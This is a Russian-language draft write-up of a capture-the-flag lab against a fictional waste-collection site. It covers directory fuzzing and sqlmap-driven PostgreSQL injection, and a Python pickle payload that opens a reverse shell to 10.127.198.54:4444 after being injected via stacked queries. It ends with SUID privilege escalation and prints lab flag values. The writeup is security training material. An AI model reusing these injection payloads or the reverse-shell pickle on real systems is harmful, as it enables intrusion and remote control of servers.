---
# "Kachrava"
---
![ЕЕЕ](images/image.png)

> [!WARNING]
> ⚠️ Лаборатория решена, но это черновая версия, а не выверенный отчёт. 
> Возможны синтаксические/орфографические ошибки, сбитая раскладка («ето» вместо «это»), лишнее экранирование Markdown и «грязные» вставки вывода терминала. 
> Ход мыслей сохранён как есть, включая тупики.

## Описание

За последние двое суток диспетчерская служба компании Kachrava оказалась 
завалена звонками. Жители центральных районов Сити жаловались на 
переполненные контейнеры во дворах, владельцы небольших магазинов и кафе
 — на скопившийся мусор у служебного входа. Операторы отвечали 
одинаково: «По нашим данным, вывоз по вашему адресу запланирован на 
следующую неделю». Клиенты недоумевали: у многих на руках были договоры с
 чётким графиком, который неукоснительно соблюдался годами. Поначалу в компании списали всё на технический 
сбой. Реальность оказалась куда серьёзнее — неизвестные проникли в 
систему и изменили расписание вывоза отходов. Последствия не заставили себя ждать. Возмущённые  клиенты начали расторгать договоры и уходить к конкурентам, а городская
 администрация инициировала проверку и пригрозила отзывом лицензии.

## Задание

Измените расписания вывоза отходов в базе данных так, чтобы они перестали 
совпадать с эталонными. Затем запустите существующий скрипт 
/app/verify_integrity в контейнере.

# Начало

Нужно как можно больше собрать инфрмации о нашем сервисе. Запускаю nmap 
</p>

```php
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    nginx 1.27.5
|_http-server-header: nginx/1.27.5
|_http-title: Kachrava \xE2\x80\x94 Private Waste Disposal. Done Right.
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

```

Ничего примечатального нет в выводе nmapa, переходим в порт 80 и видим веб страницу

![img](images/d4349e63_image.png)

По кликав на ссылки понимаю что там висят загрушки..поетому запускаю ffuf и feroxbuster 
</p>

```php
 feroxbuster -u http://10.124.249.25 
```

Результаты сканера для поиска скрытых каталогов 
</p>

![img](images/3d232a0d_image.png)

Меня тут больше всего заинтересовали следующие ендпоинты: 
</p>

<ul>
<li>
[http://10.124.249.25/api/](http://10.124.249.25/api/) 
</li>
<li>
[http://10.124.249.25/brand](http://10.124.249.25/brand)
</li>
<li>
 [http://10.124.249.25/api/track](http://10.124.249.25/api/track)
</li>
<li>
[http://10.124.249.25/api/schedules](http://10.124.249.25/api/schedules) 
</li>
</ul>

Пока ето все будут ручками проверять, запущу ffuf для директории /api и /brand 
</p>

```php
 ffuf -u "http://10.124.249.25/api/FUZZ/" -w ../SecLists-master/DirBuster-list-small.txt -mc  200,204,301,302,307,401,403,500  -e .txt,.md,.json,.js,.map,.bak,.old -t 25 

```

Страница по url адресу [http://10.124.249.25/api/track](http://10.124.249.25/api/track) возвращает данные в json формате следующего содержания: `[{"cnt":151,"page":""}]`

![img](images/ce1cd4bb_image.png)

Пока ничего интересного тут не найдено, перехожу к [http://10.124.249.25/api/schedules](http://10.124.249.25/api/schedules) 
</p>

А тут куда больше данных тоже в формате json 
</p>

![img](images/b6a2c68c_image.png)

В общем в первой и во второй странице запрещены все  HTTP-методы кроме GET, HEAD, OPTIONS 
</p>

![img](images/a6c672cf_image.png)

А вот на ендпоинте  [http://10.124.249.25/brand](http://10.124.249.25/brand) вывелась кастомная 404 страница со какими-то скриптами и ссылками..

![img](images/425289e3_image.png)

Если врнимательно посмотреть историю запросов в берпе можно увидеть такую последовательность

![img](images/2e4e434d_image.png)

После первого запроса в /brand идет второй такого формата  
</p>

```php
GET /api/track?page=%2Fbrand&event=pageview&target=body&duration=0 HTTP/1.1
```

Сервер возвращает ответ с кодом 200 и следующим json`: [{"cnt":2,"page":"/brand"}]`

Хорошо, но могу ли я как-то манипулировать значением параметра `page` или вызвать какие-нибудь ошибки? Поетому я прописала туда `/%2E%2E/%2E%2E/%2E%2E/etc/passwd` что равняется значению `/../../../etc/passwd`

Сервер вернул код 200 и json `[{"cnt":2,"page":"/../../../etc/passwd"}]`
Потом я начала убирать значения других параметров, а именно когда `duration=0 ` оствила пустым получила ошибку кодом 500…сервер пал… со следующим сообщением: **`На сервере произошла внутренняя ошибка, из-за которой не удалось выполнить ваш запрос. Возможно, сервер перегружен или в приложении возникла ошибка.`****  **

Далее просто убрала все кроме **`page`**** и **отправила такой запро**с **`api/track page=’`** и сервер пал с 500 ошибкой но с двойными кавычками работал без проблем 
</p>

В любом случае ето **интересно!**

![img](images/7d52dd6b_image.png)

В общем тут еще попахивает ssrf хотелось бы сказать,  но все тесты потвердили обратное 
</p>

Вот тут  [http://10.124.249.25/api/schedules](http://10.124.249.25/api/schedules) есть разные логи модифицированный и тд, ето значит есть точка входа регистрации, редактирования, обновления, записи и тд.. мне нужно найти ету точку…ибо пока не понятно ничего запускаю ffuf с поиском директориий  как выше… а потом нужно также прочесать /api 
</p>

```php
ffuf -u "http://10.124.249.25/FUZZ" \
  -w ../SecLists-master/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt \
  -mc 200,204,301,302,307,401,403,500 \
  -e .txt,.md,.json,.js,.map,.bak,.old \
  -recursion -recursion-depth 2 \
  -t 25
```

Результат найден новый ендпонт  http://10.124.249.25/api/schedules/search 
</p>

![img](images/18d2d79c_image.png)

При переходе также возращает json `{"count":0,"results":[]}`

![img](images/f7a2b4a2_image.png)

Так если /api/schedules  это просто выгрузка всей таблицы из бд в формате  json массива со объектами `id`, `assignedDriver`, `collectionDate`, `status`, `wasteType`вложеннными `customer` (id, name, address, email, phone, zone) и `preferences` (notes, priority, waste_type, zone)…

А search скорее всего для фильтрации, я попробовала в туда дописать `?q=Значение` ничего не выдало.. 
Я попробовала изменить `q`  на другие значения, но все равно оно дает пустой результат 
</p>

> 
`/api/schedules/search?q=Matthew
/api/schedules/search?name=Matthew
/api/schedules/search?query=Matthew
/api/schedules/search?customer=Matthew
/api/schedules/search?zone=north-delhi
/api/schedules/search?date=2026-07-31
/api/schedules/search?id=7
/api/schedules/search?status=rescheduled`
>

</p>
После долгих ручных переборов стало понятно что `/api/schedules/search?_ПАРАМЕТР_ЗНАЧЕНИЕ` не работает поетому перешла пробовать варинат без `search` ,a вставкой  такокго параметра **query-параметр для фильтрации **`/api/schedules?wasteType=organic`. ТО есть мы предпологаем, что есть некий внутри там фильтрующий сервис и он берет параметр что мы подставляем с определенным значением и ищет его и выводит только совпадающие варианты…просто вот тут у меня получилось вывести только `wasteType=organic`

![img](images/e839d0c6_image.png)

По поетому попробую етот же метод для других парамеров. В ходе перебора получилось что параметр `zone` тоже фильруемый` GET /api/schedules?zone=koramangala `

![img](images/ef7963c0_image.png)

Сервер принимает query-параметр, подставляет его в SQL-запрос (скорее всего `WHERE wasteType = '...'`), и возвращает совпадения. А все предыдущие попытки не сработали скорее всего  потому что фильтр есть только для **верхнеуровневых полей** (`wasteType`, `zone)` 
</p>

Чтобы убедиться в етом начинаю тестирование на sqlinkect. В конце зпроса  добавила просто одинарную кавычку и сервер выдал код 500…точно что-то  не так, поетому запускаю sqlmap `/api/schedules?zone=koramangala'` 
</p>

![img](images/5a123a06_image.png)

Следующей командой запускаю sqlmap 
</p>

```php
sqlmap -u "http://10.124.249.25/api/schedules?zone=koramangala" -p zone --batch --level=3 --risk=1
```

Вот и вывод sqlmap подтверждает что  параметр zone уязвим к sql инъекциям: <i>**`GET parameter 'zone' is vulnerable.`**</i> Типы инъекций: **`boolean-based blind, stacked queries, time-based blind, UNION (13 колонок) `**

![img](images/179e891f_image.png)

Далее нам необходимо посмотреть структуру таблиц и тд. А также нужно выяснить, есть ли возможность выполнять команды. Если такая возможность есть, попробуем получить шелл с помощью разрешённых функций…Но сначала структура след командой: 
</p>

```php
sqlmap -u "http://10.124.249.25/api/schedules?zone=koramangala" -p zone --batch --dbms=PostgreSQL --sql-query="SELECT table_name FROM information_schema.tables WHERE table_schema='public'"
```

Вывод `[`<i>`] cmd_exec [`</i>`] cmd_out [`<i>`] customers [`</i>`] disform_loot [`<i>`] pr_log [`</i>`] pricing_rules [`<i>`] schedules [`</i>`] secret [`<i>`] tracking_events [`</i>`] zz9`

![img](images/9be02386_image.png)

Теперь нужно пройтись по каждому из них` sqlmap -u "`[`http://10.124.249.25/api/schedules?zone=koramangala`](http://10.124.249.25/api/schedules?zone=koramangala)`" -p zone --batch --dbms=PostgreSQL --sql-query="SELECT column_name, data_type FROM information_schema.columns WHERE table_name='schedules'"` 
</p>

вывод: ` [*] `<i>` assigned_driver,text `</i>`[*]  collection_date,date [*] `<i>` customer_id,integer `</i>`[*]  id,integer [*] `<i>` preferences,jsonb `</i>`[*]  status,text  [*] waste_type,text`

Далее чекаю secret:  `X$$ ➜ sqlmap -u "http://10.124.249.25/api/schedules?zone=koramangala" -p zone --batch --dbms=PostgreSQL --sql-query="SELECT * FROM secret"`

Вывод: `SELECT * FROM secret: '280da56a-10b1-4f10-9bc9-00edb1af5f09,1'` 
</p>

Ураа первый флаг у меня!  
</p>

![img](images/b14988fa_image.png)

<h2>
Выполнение крит задания 
</h2>

Нужно двигаться дальше `cmd_exec`, `cmd_out`, `pr_log` — это таблицы для **выполнения команд** (UDF-шелл). `cmd_exec` — входные команды, `cmd_out` — вывод. Это значит, что кто-то уже настроил `sys_exec`/`sys_eval` или `COPY TO PROGRAM` и логирует команды…поетому мне бы самой хоетлось покопаться тут.

Я посмотрела привилегии и права нашего текущего пользователя, у нас все не жирно. МЫ обычный юзер с ограниченными правами.  Ето все сильно закрывает наши пути к RCE…**`app_kachrava`**: `rolsuper=false`, `rolcreaterole=false`, `rolcreatedb=false`, `rolcanlogin=true`

У меня после долгих копаний есть такой вывод, я могу создатв и публиковать получается что-то `SELECT has_schema_privilege('app_kachrava','public','CREATE'): 'true'`

А еще в системе есть  юзер kachrava с rolsuper=true, нужно как-то к нему получить доступ…

> `SELECT rolname, rolsuper, rolcanlogin FROM pg_roles WHERE rolcanlogin=true [2]:
> [`<i>`] app_kachrava,false,true
> [`</i>`] kachrava,true,true`

Кажется ситуация тупиковая, ибо у моего пользователя нет каких-либо прав чтобы как-то получить RCE…либо я просто не понимаю что-то. Может ли быть так что в базе данных есть два пользователя которые запустили базу данных и каждого из них своя роль, и если получить доступ к одной бд в которой есть супер пользователь то можно ли как-то подняться? 
</p>

В общем я вспомнила про ошибку 500 на одинарную кавычку в /api/track?page=*  и прогнла через sqlmap и етот параметр уязвим! 
</p>

```php
[23:03:54] [INFO] checking if the injection point on GET parameter 'page' is a false positive
GET parameter 'page' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
sqlmap identified the following injection point(s) with a total of 59 HTTP(s) requests:
---
Parameter: page (GET)
    Type: time-based blind
    Title: PostgreSQL > 8.1 AND time-based blind
    Payload: page=test' AND 1751=(SELECT 1751 FROM PG_SLEEP(5)) AND 'WDQP'='WDQP
```

![img](images/c88cb40b_image.png)

Sqlmap  показывает только инъекцию типа time-based blind, он не показал `stacked queries`, хотя на `zone` показывал `boolean, stacked, time, UNION`. Значит, контекст `page` сложнее..поетому ручками пришилось пройтись повторно по самым популярным типам.. 
</p>

А пока запускаю sqlmap для дампа бдшки…и вывод: 
</p>

```sql
SELECT table_name FROM information_schema.tables WHERE table_schema='public' [10]:
[*] cmd_exec
[*] cmd_out
[*] customers
[*] disform_loot
[*] pr_log
[*] pricing_rules
[*] schedules
[*] secret
[*] tracking_events
[*] zz9
```

Хм тут говорится что я в етой сессии тоже обычный пользователь` SELECT current_user, session_user, current_database(): 'app_kachrava,app_kachrava,kachrava' ` 
</p>

В общем покапавших в запущенных процессах нашла процесс запущенный от имени суперпользователя..ето **фоновый процесс**, который работает от имени `kachrava ` 
</p>

`[*] kachrava,, ,1  — ⚠️ СЕАНС ОТ СУПЕРПОЛЬЗОВАТЕЛЯ kachrava!`

```php
back-end DBMS: PostgreSQL
[15:36:48] [INFO] fetching SQL SELECT statement query output: 'SELECT usename::text, application_name::text, state::text, count(*)::text FROM pg_stat_activity GROUP BY usename, application_name, state'
SELECT usename::text, application_name::text, state::text, count(*)::text FROM pg_stat_activity GROUP BY usename, application_name, state [3]:
[*]  ,, ,4
[*] app_kachrava,,active,1
[*] kachrava,, ,1
```

Ето большой успех далее нужно узать де**тальную информацию о сеансе ****`kachrava`**** (pid, query, state, backend_start) следующей командой **

```bash
sqlmap -u "http://10.124.249.25/api/schedules?zone=koramangala" -p zone --batch --dbms=PostgreSQL --technique=U --sql-query="SELECT pid::text, state::text, query::text, backend_start::text, state_change::text, wait_event_type::text, wait_event::text FROM pg_stat_activity WHERE usename='kachrava'"
```

Ответ **`pid = 31`**  сеанс `kachrava` существует, PID 31 (очень низкий скорее всего, **фоновый worker, нужно как-то попытаться тригенуть его **

```php
                           
SELECT pid::text, state::text, query::text, backend_start::text, state_change::text, wait_event_type::text, wait_event::text FROM pg_stat_activity WHERE usename='kachrava': '31, ,<insufficient privilege>, , , ,'
```

В общем ситуация не понятная пока. Я думаю нужно изучить стркутуру каждой таблицы что тут указано: 
</p>

```sql
[*] cmd_exec
[*] cmd_out
[*] customers
[*] disform_loot
[*] pr_log
[*] pricing_rules
[*] schedules
[*] secret
[*] tracking_events
```

Я посмотрела и меня зантересовали `pricing_rules` и `tracking_events, schedules`

Вывод для `pricing_rules` , в `pricing_rules` есть колонка `rule_data` типа **byte ** это очень подозрительно…бинарные данные в бдшке обычно  файлы, либо сериализованные объекты

```sql
[16:54:36] [INFO] fetching SQL SELECT statement query output: 'SELECT column_name::text, data_type::text FROM information_schema.columns WHERE table_name='pricing_rules' ORDER BY ordinal_position'
SELECT column_name::text, data_type::text FROM information_schema.columns WHERE table_name='pricing_rules' ORDER BY ordinal_position [5]:
[*] active,boolean
[*] description,text
[*] id,integer
[*] name,text
[*] rule_data,bytea
```

Далее `tracking_events`

```sql
SELECT column_name::text, data_type::text FROM information_schema.columns WHERE table_name='tracking_events' ORDER BY ordinal_position [6]:
[*] created_at,timestamp without time zone
[*] duration_ms,integer
[*] event_type,text
[*] id,integer
[*] page,text
[*] target,text
```

И `schedules`

```sql
SELECT column_name::text, data_type::text FROM information_schema.columns WHERE table_name='schedules' ORDER BY ordinal_position [7]:
[*] assigned_driver,text
[*] collection_date,date
[*] customer_id,integer
[*] id,integer
[*] preferences,jsonb
[*] status,text
[*] waste_type,text
```

Меня заинтересовали значения в**` prcing_rules.rule_data`****  и ** **`schedules.preferences`**** **

Какие-то данные разных палодов от предыдущих пользователей.. Колонка `rule_data` типа  содержала данные в формате **pickle protocol 2**. В hex-дампе видны ASCII-фрагменты `cposix`, `system`, `echo`  ео признак сериализованного Python-объекта. Вот  хранится:  
</p>

> 
`91337,d,false,d,800263706f7369780a73797374656d0a58070600006563686f206157317762334a304947397a4c484e31596e427962324e6c63334d7363484e35593239775a7a494b6157317762334a3049474a68633255324e41706a62575139596d467a5a5459304c6d49324e47526c5932396b5a53676e596c6430613246595357644d4d314a3059304d35625746365357644e616a5232576b64574d6b77794e544669523363335930684b63474a75556d314a51324e7153564d35615746584e485a6a4d6d686a596d3134656b6c444d584e5a5530463259323035646d52444f57316952305a75`

![img](images/7ca06726_image.png)

Далле иссходя из етого навайбкодив генерируем пайлод с помощью скрипта ниже, так как он 
</p>

![img](images/4858a1b0_image.png)

```php
import pickle

class Exploit:
    def __reduce__(self):
        cmd = "python3 -c \"import socket,os,pty;s=socket.socket();s.connect(('10.127.198.54',4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn('/bin/bash')\""
        return (eval, (f"__import__('os').system({cmd!r})",))

print(pickle.dumps(Exploit(), protocol=0).hex())
```

Hex-строку я подставила в stacked-запрос через `page` .

#### SQL ошибка на page

Мы помним что при одинарной кавычке получаем ошибку с кодом 500: 
</p>

```bash
curl -s -o /dev/null -w "%{http_code}\n" \
  "http://10.124.249.25/api/track?page=test'"
  
### <title>500 Internal Server Error</title>  
```

Sqlmap подтверждает time-based blind, можно проверить ручками: 
</p>

```bash
time curl -s -G "http://10.124.249.25/api/track" \
  --data-urlencode "page=test' AND 1246=(SELECT 1246 FROM PG_SLEEP(10)) AND 'CzWs'='CzWs"
```

![img](images/aaefede3_image.png)


То есть тут не никаких ошибок,  запрос полностью закрывается и на выходе получаем `[{"cnt":777,"page":"test"}]` , ето значит синтаксис запроса корректно закрывается приложением.
Обратите внимание, что в полезной нагрузке отсутствует символ комментария (`--`), а замыкающее условие `'CzWs'='CzWs` оставлено без закрывающей кавычки  она подставляется самим приложением, ибо при попытке подставить `--` и `'`  приложение падало 
</p>

![img](images/b5f30a7d_image.png)

А при попытке выполнить второй запрос через `;` (`test'; SELECT 1; --`) запрос также ломается и сервер сбрасывает соединение (`000`)

```bash
curl -s -o /dev/null -w "%{http_code}\n" \
  "http://10.124.249.25/api/track?page=test'; SELECT 1; --"
```

Почему запрос падает при обрезке хвоста? Посмотрим на обычный ответ сервера:`[{"cnt":777,"page":"test"}]`

Поле `cnt` - это результат функции `COUNT(*)`, которая подсчитывает количество записей для каждой страницы. По правилам SQL (и PostgreSQL) такой подсчёт не может работать вместе с обычным полем `page` без группировки в конце (`GROUP BY page`).

То есть по структуре ответа и поведению приложения, предполагаю, что запрос имеет следующую структуру

```sql
SELECT page, COUNT(*) AS cnt FROM tracking_events WHERE page = 'ВВОД_НАШ' GROUP BY page
```

Когда мы ставим `;` или `--`, мы отрезаем этот обязательный `GROUP BY page` от первого `SELECT`, и база сразу выкидывает ошибку. Следующий момент:

#### Почему `page` может, а `zone` нет?

Оба параметра попадают в **разные SQL-запросы. **`page`  контекст `tracking_events` поетому запрос приложения примерно такой:

```sql
SELECT page, COUNT(*) AS cnt
FROM tracking_events
WHERE page = '<page>'
GROUP BY page
```

Когда  запрос подставляется `page=x' GROUP BY page; UPDATE ...; SELECT ...`:


- В `tracking_events` есть колонка **`page`** —-`GROUP BY page` синтаксически корректно.
- `;` разрывает запрос, `UPDATE` выполняется успешно 
</li>

```sql
SELECT page, COUNT(*)
FROM tracking_events
WHERE page = 'x' GROUP BY page; UPDATE ...; SELECT ... -- '
GROUP BY page
```

А в `zone` — контекст `schedules` + `customers`
Запрос приложения примерно такой:

```sql
SELECT s.id, s.collection_date, ...
FROM schedules s
JOIN customers c ON s.customer_id = c.id
WHERE s.preferences->>'zone' = '<zone>'
```

Когда запрос подставляется `zone=koramangala' GROUP BY page; UPDATE ...; SELECT ...`:

```sql
SELECT s.id, ...
FROM schedules s
JOIN customers c ON ...
WHERE s.preferences->>'zone' = 'koramangala' GROUP BY page; UPDATE ...; SELECT ... -- '
```

- В **`schedules`** и **`customers`** нет колонки **`page`** — `GROUP BY page` вызывает SQL-ошибку.
- Запрос падает до `;`, поэтому `UPDATE` не выполняется и получаем ошибку 500

#### Получение шела!

```bash
HEX="ВОТ_СЮДЫ_HEX"
PAYLOAD="test' GROUP BY page; UPDATE pricing_rules SET rule_data=decode('$HEX','hex'), active=true WHERE id=91337; SELECT 'x' AS page, 1 AS cnt FROM tracking_events WHERE '1'='1' AND page='"

curl -s -G "http://10.124.249.25/api/track" \
  --data-urlencode "page=$PAYLOAD" \
  -o /dev/null -w "HTTP %{http_code}\n"

```

![img](images/f9b16f6f_image.png)

После `UPDATE` приложение при следующем обращении (или фоново) вызывает `pickle.loads` → `eval` → `os.system` → reverse shell на нашем устройстве `IP:4444.` УРА шел у меня 
</p>

![img](images/16a7c660_image.png)

Далее выполняем условие критического задания и получаем флаг!

![img](images/d8df8f51_image.png)

Флаг принят!

![img](images/9c6d2bbf_image.png)

далее rce флаг запускаем просто /home/rceflag и флаг у нас

![img](images/0d806063_image.png)

В общем я докер контейнере, нужно выбраться чтобы получить lpe флаг. Пока  думала я, при переборе SUID файлов я наккнулась на `-rws--x--x 1 root root 16176 ... rceflag` . Владец етого файла root при запуске от `appuser` (uid=999) процесс получает **эффективный ****`UID 0 (root)`** и может читать файлы, недоступные `appuser` 
</p>

Что мы и делаем: 
</p>

```php
appuser@2aa4c5c7cd55:/tmp$ /home/rceflag /root/flags/ue/ue.flag
/home/rceflag /root/flags/ue/ue.flag
7c7c821f-6be3-4a6e-a500-dd718d30b925appuser@2aa4c5c7cd55:/tmp$ 

```

Ураа флаг у нас! На етом все 
</p>

![img](images/6a1c1131_image.png)

